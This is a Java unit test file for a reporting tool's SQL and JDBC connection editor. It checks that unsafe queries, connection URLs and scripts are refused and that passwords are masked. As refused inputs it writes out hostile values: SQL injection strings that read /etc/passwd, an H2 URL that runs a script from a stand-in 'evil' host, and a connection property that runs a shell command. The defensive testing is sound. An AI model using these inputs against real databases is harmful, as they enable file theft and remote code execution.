/* SPDX-FileCopyrightText: 2026 CrossWalk Data
 * SPDX-License-Identifier: LicenseRef-CrossWalk-Proprietary */

package com.crosswalkdata.studio.reporting.designer;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.node.ArrayNode;
import com.fasterxml.jackson.databind.node.ObjectNode;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.pentaho.reporting.engine.classic.core.ClassicEngineBoot;
import org.pentaho.reporting.engine.classic.core.CompoundDataFactory;
import org.pentaho.reporting.engine.classic.core.MasterReport;
import org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.DriverConnectionProvider;
import org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.JndiConnectionProvider;
import org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.SQLReportDataFactory;
import org.pentaho.reporting.engine.classic.core.parameters.DefaultParameterDefinition;
import org.pentaho.reporting.engine.classic.core.parameters.PlainParameter;
import com.crosswalkdata.studio.reporting.sources.JdbcPolicy;

import java.io.File;
import java.nio.file.Files;
import java.util.Set;

import static org.junit.jupiter.api.Assertions.*;

/**
 * RD-3.2 (CWBA-246) and CWBA-298: the SQL / JNDI editor. Queries edit and save; a connection that isn't approved is
 * refused with a message; embedded connections follow the JDBC policy on save and on every designer run; scripts are
 * shown and never set or changed, and the designer doesn't run scripted queries; passwords never reach the document.
 */
class SqlEditorTest {
  static byte[] salesSummary;
  static final Set<String> APPROVED = Set.of( "SampleData" );

  @BeforeAll
  static void boot() throws Exception {
    ClassicEngineBoot.getInstance().start();
    salesSummary = Files.readAllBytes( new File( DocumentReaderTest.CORPUS, "Operational Reports/Sales Summary.prpt" ).toPath() );
  }

  @BeforeEach
  void author() {
    ConnectionRules.policy = JdbcPolicy::defaults;
    ConnectionRules.approvedJndi = APPROVED::contains;
    ConnectionRules.mayWriteQueries = () -> true;
    ConnectionRules.admin = () -> false;
  }

  @AfterEach
  void reset() {
    author();
    DesignerFields.queryable = DesignerFields.QUERYABLE::contains;
  }

  static ObjectNode sql( ObjectNode doc, int i ) {
    return (ObjectNode) doc.get( "report" ).get( "dataSources" ).get( i ).get( "sql" );
  }

  static String refusal( byte[] prpt, ObjectNode doc ) {
    return assertThrows( DocumentApplier.Refused.class, () -> DocumentSave.save( prpt, doc ) ).getMessage();
  }

  static SQLReportDataFactory sqlOf( byte[] prpt ) throws Exception {
    return (SQLReportDataFactory) ReportData.sources( DocumentIO.parse( prpt ).getDataFactory() ).get( 0 );
  }

  /** A report on one SQL source with the given connection and queries (name, text, script). */
  static byte[] report( org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.ConnectionProvider c, String[]... queries ) throws Exception {
    MasterReport r = new MasterReport();
    SQLReportDataFactory df = new SQLReportDataFactory( c );
    for ( String[] q : queries ) {
      df.setQuery( q[ 0 ], q[ 1 ], q.length > 2 ? "groovy" : null, q.length > 2 ? q[ 2 ] : null );
    }
    CompoundDataFactory cdf = new CompoundDataFactory();
    cdf.add( df );
    r.setDataFactory( cdf );
    r.setQuery( queries[ 0 ][ 0 ] );
    DefaultParameterDefinition params = new DefaultParameterDefinition();
    params.addParameterDefinition( new PlainParameter( "REGION", String.class ) );
    r.setParameterDefinition( params );
    return DocumentWriter.write( r );
  }

  static DriverConnectionProvider jdbc( String url, String password ) {
    DriverConnectionProvider d = new DriverConnectionProvider();
    d.setDriver( "org.postgresql.Driver" );
    d.setUrl( url );
    d.setProperty( "user", "reports" );
    if ( password != null ) {
      d.setProperty( "password", password );
    }
    return d;
  }

  @Test
  void advancedQueriesEditAndSave() throws Exception {
    ObjectNode doc = DocumentSaveTest.doc( salesSummary );
    ObjectNode s = sql( doc, 0 );
    assertEquals( "jndi", s.at( "/connection/kind" ).asText() );
    assertEquals( "SampleData", s.at( "/connection/name" ).asText() );
    assertTrue( s.at( "/texts/Query 1" ).asText().contains( "${REGION}" ) );
    assertEquals( 0, s.get( "scripts" ).size() );
    String edited = "SELECT CUSTOMER_W_TER.CUSTOMERNAME FROM CUSTOMER_W_TER WHERE CUSTOMER_W_TER.TERRITORY = ${REGION}";
    ( (ObjectNode) s.get( "texts" ) ).put( "Query 1", edited );
    doc.with( "report" ).put( "queryLimit", 500 ).put( "queryTimeout", 30 );
    byte[] saved = DocumentSave.save( salesSummary, doc );
    assertEquals( edited, sqlOf( saved ).getQuery( "Query 1" ) );
    MasterReport r = DocumentIO.parse( saved );
    assertEquals( 500, r.getQueryLimit() );
    assertEquals( 30, r.getQueryTimeout() );
    // a new query with its text
    ObjectNode again = DocumentSaveTest.doc( saved );
    ( (ArrayNode) again.at( "/report/dataSources/0/queries" ) ).add( "Regions" );
    ( (ObjectNode) sql( again, 0 ).get( "texts" ) ).put( "Regions", "SELECT DISTINCT TERRITORY FROM CUSTOMER_W_TER" );
    assertEquals( "SELECT DISTINCT TERRITORY FROM CUSTOMER_W_TER", sqlOf( DocumentSave.save( saved, again ) ).getQuery( "Regions" ) );
  }

  @Test
  void aConnectionThatIsntApprovedIsRefused() throws Exception {
    ObjectNode doc = DocumentSaveTest.doc( salesSummary );
    ( (ObjectNode) sql( doc, 0 ).get( "connection" ) ).put( "name", "Finance" );
    assertTrue( refusal( salesSummary, doc ).contains( "isn't approved" ) );
    // queries written on a connection that isn't approved
    ConnectionRules.approvedJndi = n -> false;
    doc = DocumentSaveTest.doc( salesSummary );
    ( (ObjectNode) sql( doc, 0 ).get( "texts" ) ).put( "Query 1", "SELECT 1 FROM CUSTOMER_W_TER" );
    assertTrue( refusal( salesSummary, doc ).contains( "isn't approved" ) );
  }

  @Test
  void writingQueriesNeedsThePermissionAndPassesTheGuard() throws Exception {
    ConnectionRules.mayWriteQueries = () -> false;
    ObjectNode doc = DocumentSaveTest.doc( salesSummary );
    ( (ObjectNode) sql( doc, 0 ).get( "texts" ) ).put( "Query 1", "SELECT 1 FROM CUSTOMER_W_TER" );
    assertTrue( refusal( salesSummary, doc ).contains( "Write Report Queries" ) );
    ConnectionRules.mayWriteQueries = () -> true;
    for ( String bad : new String[] { "DELETE FROM CUSTOMER_W_TER", "SELECT 1; DROP TABLE CUSTOMER_W_TER", "SELECT * FROM T WHERE A = ${NOT_A_PARAM}",
      "SELECT 1 -- hidden", "WITH x AS (DELETE FROM t RETURNING *) SELECT * FROM x", "SELECT FILE_READ('/etc/passwd') FROM CUSTOMER_W_TER",
      "SELECT * FROM CSVREAD('/etc/passwd')" } ) {
      ObjectNode d = DocumentSaveTest.doc( salesSummary );
      ( (ObjectNode) sql( d, 0 ).get( "texts" ) ).put( "Query 1", bad );
      assertNotNull( refusal( salesSummary, d ), bad );
    }
    // administrators aren't held to the guard
    ConnectionRules.admin = () -> true;
    ObjectNode d = DocumentSaveTest.doc( salesSummary );
    ( (ObjectNode) sql( d, 0 ).get( "texts" ) ).put( "Query 1", "SELECT 1 FROM CUSTOMER_W_TER -- admin note" );
    assertNotNull( DocumentSave.save( salesSummary, d ) );
  }

  @Test
  void passwordsNeverReachTheDocumentAndAreReplaceOnly() throws Exception {
    byte[] prpt = report( jdbc( "jdbc:postgresql://db/sales?ssl=true&password=urlsecret", "propsecret" ), new String[] { "q", "SELECT 1" } );
    ObjectNode doc = DocumentSaveTest.doc( prpt );
    String all = doc.toString();
    assertFalse( all.contains( "urlsecret" ) || all.contains( "propsecret" ), all );
    JsonNode c = sql( doc, 0 ).get( "connection" );
    assertEquals( "jdbc", c.get( "kind" ).asText() );
    assertTrue( c.get( "passwordSaved" ).asBoolean() );
    assertTrue( c.get( "urlHidden" ).asBoolean() );
    assertEquals( "jdbc:postgresql://db/sales?ssl=true&password=" + SqlSources.HIDDEN, c.get( "url" ).asText() );
    // changing the user keeps the stored URL and password
    ( (ObjectNode) sql( doc, 0 ).get( "connection" ) ).put( "user", "analyst" );
    DriverConnectionProvider d = (DriverConnectionProvider) sqlOf( DocumentSave.save( prpt, doc ) ).getConnectionProvider();
    assertEquals( "analyst", d.getProperty( "user" ) );
    assertEquals( "propsecret", d.getProperty( "password" ) );
    assertEquals( "jdbc:postgresql://db/sales?ssl=true&password=urlsecret", d.getUrl() );
    // a new password replaces it
    doc = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( doc, 0 ).get( "connection" ) ).put( "password", "newsecret" );
    assertEquals( "newsecret", ( (DriverConnectionProvider) sqlOf( DocumentSave.save( prpt, doc ) ).getConnectionProvider() ).getProperty( "password" ) );
    // a changed URL can't keep the mask
    doc = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( doc, 0 ).get( "connection" ) ).put( "url", "jdbc:postgresql://other/sales?password=" + SqlSources.HIDDEN );
    assertTrue( refusal( prpt, doc ).contains( "hidden part" ) );
    // user:password@ in a URL is masked too
    assertEquals( "jdbc:postgresql://u:" + SqlSources.HIDDEN + "@db/x", SqlSources.redact( "jdbc:postgresql://u:p4ss@db/x" ) );
  }

  @Test
  void embeddedConnectionsFollowThePolicyOnSave() throws Exception {
    byte[] prpt = report( jdbc( "jdbc:postgresql://db/sales", "pw" ), new String[] { "q", "SELECT 1" } );
    String[] bad = { "jdbc:postgresql://db/sales?socketFactory=x.Y", "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'",
      "jdbc:mysql://db/x?allowLoadLocalInfile=true" };
    for ( String u : bad ) {
      ObjectNode doc = DocumentSaveTest.doc( prpt );
      ObjectNode c = (ObjectNode) sql( doc, 0 ).get( "connection" );
      c.put( "url", u ).putNull( "driver" );
      assertNotNull( refusal( prpt, doc ), u );
    }
    // embedded H2 / HSQLDB in memory: administrators only (review of #57)
    for ( String u : new String[] { "jdbc:h2:mem:x", "jdbc:hsqldb:mem:x" } ) {
      ObjectNode d = DocumentSaveTest.doc( prpt );
      ( (ObjectNode) sql( d, 0 ).get( "connection" ) ).put( "url", u ).putNull( "driver" );
      assertTrue( refusal( prpt, d ).contains( "administrators" ), u );
    }
    ConnectionRules.admin = () -> true;
    ObjectNode d = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( d, 0 ).get( "connection" ) ).put( "url", "jdbc:h2:mem:x" ).putNull( "driver" );
    assertNotNull( DocumentSave.save( prpt, d ) );
    ConnectionRules.admin = () -> false;
    // a driver class that isn't known for the URL
    ObjectNode doc = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( doc, 0 ).get( "connection" ) ).put( "driver", "com.example.Evil" ).put( "url", "jdbc:postgresql://db/other" );
    assertTrue( refusal( prpt, doc ).contains( "isn't a known driver" ) );
    // JNDI only
    ConnectionRules.policy = () -> new JdbcPolicy( JdbcPolicy.Mode.JNDI_ONLY, null );
    doc = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( doc, 0 ).get( "connection" ) ).put( "url", "jdbc:postgresql://db/other" );
    assertTrue( refusal( prpt, doc ).contains( "JNDI" ) );
    // an allowed plain URL saves
    ConnectionRules.policy = JdbcPolicy::defaults;
    doc = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( doc, 0 ).get( "connection" ) ).put( "url", "jdbc:postgresql://db/other?ssl=true" );
    assertEquals( "jdbc:postgresql://db/other?ssl=true", ( (DriverConnectionProvider) sqlOf( DocumentSave.save( prpt, doc ) ).getConnectionProvider() ).getUrl() );
  }

  @Test
  void theDesignerDoesntOpenConnectionsThePolicyRefuses() throws Exception {
    DriverConnectionProvider h2 = jdbc( "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'", null );
    h2.setDriver( "org.h2.Driver" );
    MasterReport r = DocumentIO.parse( report( h2, new String[] { "q", "SELECT 1" } ) );
    ObjectNode fields = DesignerFields.fields( r, 5000, null );
    assertTrue( fields.get( "notes" ).toString().contains( "INIT" ), fields.toString() );
    assertTrue( DesignerFields.preview( r, "q", 10 ).get( "error" ).asText().contains( "isn't opened" ) );
    assertTrue( DesignerFields.firstRow( r ).isEmpty() );
    assertNull( DesignerFields.rows( r, new String[] { "X" } ) );
    // SQL_CONNECT
    DriverConnectionProvider d = jdbc( "jdbc:postgresql://db/x", null );
    d.setProperty( "SQL_CONNECT", "COPY x TO PROGRAM 'id'" );
    MasterReport r2 = DocumentIO.parse( report( d, new String[] { "q", "SELECT 1" } ) );
    assertTrue( DesignerFields.preview( r2, "q", 10 ).get( "error" ).asText().contains( "SQL_CONNECT" ) );
  }

  @Test
  void scriptsAreShownNeverChangedAndNotRun() throws Exception {
    byte[] prpt = report( new JndiConnectionProvider( "SampleData", null, null ), new String[] { "q", "SELECT 1", "return query + ' WHERE 1=1'" },
      new String[] { "plain", "SELECT 2" } );
    ObjectNode doc = DocumentSaveTest.doc( prpt );
    assertEquals( "groovy", sql( doc, 0 ).at( "/scripts/q" ).asText() );
    assertFalse( doc.toString().contains( "WHERE 1=1" ), "the script's code isn't sent" );
    // changing, removing or adding a script is refused
    ( (ObjectNode) sql( doc, 0 ).get( "scripts" ) ).put( "q", "javascript" );
    assertTrue( refusal( prpt, doc ).contains( "scripts" ) );
    doc = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( doc, 0 ).get( "scripts" ) ).remove( "q" );
    assertTrue( refusal( prpt, doc ).contains( "scripts" ) );
    doc = DocumentSaveTest.doc( prpt );
    ( (ObjectNode) sql( doc, 0 ).get( "scripts" ) ).put( "plain", "groovy" );
    assertTrue( refusal( prpt, doc ).contains( "scripts" ) );
    doc = DocumentSaveTest.doc( prpt );
    sql( doc, 0 ).put( "globalScript", "groovy" );
    assertTrue( refusal( prpt, doc ).contains( "scripts" ) );
    // renaming a scripted query keeps its script (the editor moves its entry)
    doc = DocumentSaveTest.doc( prpt );
    ObjectNode src = (ObjectNode) doc.at( "/report/dataSources/0" );
    src.putArray( "queries" ).add( "q2" ).add( "plain" );
    src.putObject( "renamed" ).put( "q2", "q" );
    ObjectNode s = sql( doc, 0 );
    ( (ObjectNode) s.get( "scripts" ) ).remove( "q" );
    ( (ObjectNode) s.get( "scripts" ) ).put( "q2", "groovy" );
    ( (ObjectNode) s.get( "texts" ) ).put( "q2", s.at( "/texts/q" ).asText() ).remove( "q" );
    doc.with( "report" ).put( "query", "q2" );
    SQLReportDataFactory after = sqlOf( DocumentSave.save( prpt, doc ) );
    assertEquals( "return query + ' WHERE 1=1'", after.getScript( "q2" ) );
    // the designer doesn't run scripted queries: field list and preview say why
    MasterReport r = DocumentIO.parse( prpt );
    assertTrue( DesignerFields.fields( r, 5000, "q" ).get( "notes" ).toString().contains( "has a script" ) );
    assertTrue( DesignerFields.preview( r, "q", 10 ).get( "error" ).asText().contains( "has a script" ) );
    assertTrue( DesignerFields.firstRow( r ).isEmpty() );
    assertTrue( DesignerFields.test( r, "d0", "q", "SELECT 3" ).get( "error" ).asText().contains( "has a script" ) );
  }

  @Test
  void newSqlSourcesFollowTheSameRules() throws Exception {
    byte[] prpt = report( new JndiConnectionProvider( "SampleData", null, null ), new String[] { "q", "SELECT 1" } );
    ObjectNode doc = DocumentSaveTest.doc( prpt );
    ObjectNode n = ( (ArrayNode) doc.at( "/report/dataSources" ) ).addObject();
    n.put( "id", "new:1" ).put( "class", SQLReportDataFactory.class.getName() ).putArray( "queries" ).add( "Orders" );
    ObjectNode s = n.putObject( "sql" );
    s.putObject( "connection" ).put( "kind", "jndi" ).put( "name", "SampleData" );
    s.putObject( "texts" ).put( "Orders", "SELECT * FROM ORDERS" );
    s.putObject( "scripts" );
    byte[] saved = DocumentSave.save( prpt, doc );
    SQLReportDataFactory added = (SQLReportDataFactory) ReportData.sources( DocumentIO.parse( saved ).getDataFactory() ).get( 1 );
    assertEquals( "SELECT * FROM ORDERS", added.getQuery( "Orders" ) );
    assertEquals( "SampleData", SqlSources.connection( added.getConnectionProvider() ).get( "name" ).asText() );
    // on a connection that isn't approved, or with a script, or without the permission
    s.with( "connection" ).put( "name", "Finance" );
    assertTrue( refusal( prpt, doc ).contains( "isn't approved" ) );
    s.with( "connection" ).put( "name", "SampleData" );
    s.with( "scripts" ).put( "Orders", "groovy" );
    assertTrue( refusal( prpt, doc ).contains( "scripts" ) );
    s.putObject( "scripts" );
    ConnectionRules.mayWriteQueries = () -> false;
    assertTrue( refusal( prpt, doc ).contains( "Write Report Queries" ) );
  }

  @Test
  void theTestRunUsesTheStoredConnectionAndTheRules() throws Exception {
    MasterReport r = DocumentIO.parse( salesSummary );
    ConnectionRules.mayWriteQueries = () -> false;
    assertThrows( SecurityException.class, () -> DesignerFields.test( r, "d0", "Query 1", "SELECT 1 FROM CUSTOMER_W_TER" ) );
    ConnectionRules.mayWriteQueries = () -> true;
    assertTrue( DesignerFields.test( r, "d0", "Query 1", "DELETE FROM CUSTOMER_W_TER" ).get( "error" ).asText().contains( "SELECT" ) );
    assertTrue( DesignerFields.test( r, "d9", "Query 1", "SELECT 1" ).get( "error" ).asText().contains( "Save the report first" ) );
    ConnectionRules.approvedJndi = x -> false;
    assertTrue( DesignerFields.test( r, "d0", "Query 1", "SELECT 1 FROM CUSTOMER_W_TER" ).get( "error" ).asText().contains( "isn't approved" ) );
  }

  @Test
  void rowLimitAndTimeoutAreBounded() throws Exception {
    for ( Object[] bad : new Object[][] { { "queryLimit", -5 }, { "queryLimit", 2_000_000 }, { "queryTimeout", 7200 }, { "queryTimeout", 1.5 } } ) {
      ObjectNode doc = DocumentSaveTest.doc( salesSummary );
      if ( bad[ 1 ] instanceof Integer ) {
        doc.with( "report" ).put( (String) bad[ 0 ], (Integer) bad[ 1 ] );
      } else {
        doc.with( "report" ).put( (String) bad[ 0 ], (Double) bad[ 1 ] );
      }
      assertTrue( refusal( salesSummary, doc ).contains( "whole number" ), bad[ 0 ] + "=" + bad[ 1 ] );
    }
  }

  /** The error of a test run that got as far as opening its connection (none is set up here). */
  static boolean reachedTheConnection( ObjectNode out ) {
    String e = out.path( "error" ).asText( "" );
    return !e.contains( "Save the report first" ) && !e.contains( "isn't approved" ) && !e.contains( "SELECT" ) && !e.contains( "Write Report Queries" );
  }

  @Test
  void aNewSourceRunsOnAnApprovedServerConnectionBeforeSaving() throws Exception {
    MasterReport r = DocumentIO.parse( salesSummary );
    int before = ReportData.sources( r.getDataFactory() ).size();
    ObjectNode out = DesignerFields.test( r, "n1", "Query 9", "SELECT 1 FROM CUSTOMER_W_TER", null, "SampleData" );
    assertTrue( reachedTheConnection( out ), out.toString() );
    // nothing is saved: the stored report keeps its sources and has no new query
    assertEquals( before, ReportData.sources( r.getDataFactory() ).size() );
    assertFalse( ReportData.queryNames( r ).contains( "Query 9" ) );
  }

  @Test
  void aChangedServerConnectionRunsOnTheOneShown() throws Exception {
    MasterReport r = DocumentIO.parse( salesSummary );
    ConnectionRules.approvedJndi = Set.of( "Other" )::contains; // the stored one (SampleData) isn't approved now
    ObjectNode out = DesignerFields.test( r, "d0", "Query 1", "SELECT 1 FROM CUSTOMER_W_TER", null, "Other" );
    assertTrue( reachedTheConnection( out ), out.toString() );
    org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.ConnectionProvider kept =
      ( (org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.SQLReportDataFactory)
        ReportData.sources( r.getDataFactory() ).get( 0 ) ).getConnectionProvider();
    // the stored report keeps its own connection (CWBA-1414: whichever JNDI provider class carries the name)
    assertEquals( "SampleData", SqlSources.connection( kept ).get( "name" ).asText() );
  }

  @Test
  void anUnsavedServerConnectionPassesEveryCheckOfASavedRun() throws Exception {
    MasterReport r = DocumentIO.parse( salesSummary );
    // approval is checked on the server, whatever the page shows
    assertTrue( DesignerFields.test( r, "n1", "Query 9", "SELECT 1", null, "NotApproved" ).get( "error" ).asText().contains( "isn't approved" ) );
    assertTrue( DesignerFields.test( r, "n1", "Query 9", "SELECT 1", null, " " ).get( "error" ).asText().contains( "isn't approved" ) );
    // statements that write are refused (the shared SQL rules)
    for ( String write : new String[] { "DELETE FROM CUSTOMER_W_TER", "UPDATE CUSTOMER_W_TER SET X = 1", "DROP TABLE CUSTOMER_W_TER",
      "SELECT 1; DELETE FROM CUSTOMER_W_TER" } ) {
      String e = DesignerFields.test( r, "n1", "Query 9", write, null, "SampleData" ).path( "error" ).asText( "" );
      // refused by the rules, before any connection is opened
      assertFalse( e.isEmpty() || e.contains( "couldn't be run" ), write + ": " + e );
    }
    // the permission
    ConnectionRules.mayWriteQueries = () -> false;
    assertThrows( SecurityException.class, () -> DesignerFields.test( r, "n1", "Query 9", "SELECT 1", null, "SampleData" ) );
    ConnectionRules.mayWriteQueries = () -> true;
    // a name another source answers
    assertTrue( DesignerFields.test( r, "n1", "Query 1", "SELECT 1", null, "SampleData" ).get( "error" ).asText().contains( "rename one" ) );
    // without a server connection, an unsaved source still saves first
    assertTrue( DesignerFields.test( r, "n1", "Query 9", "SELECT 1", null, null ).get( "error" ).asText().contains( "Save the report first" ) );
  }
}
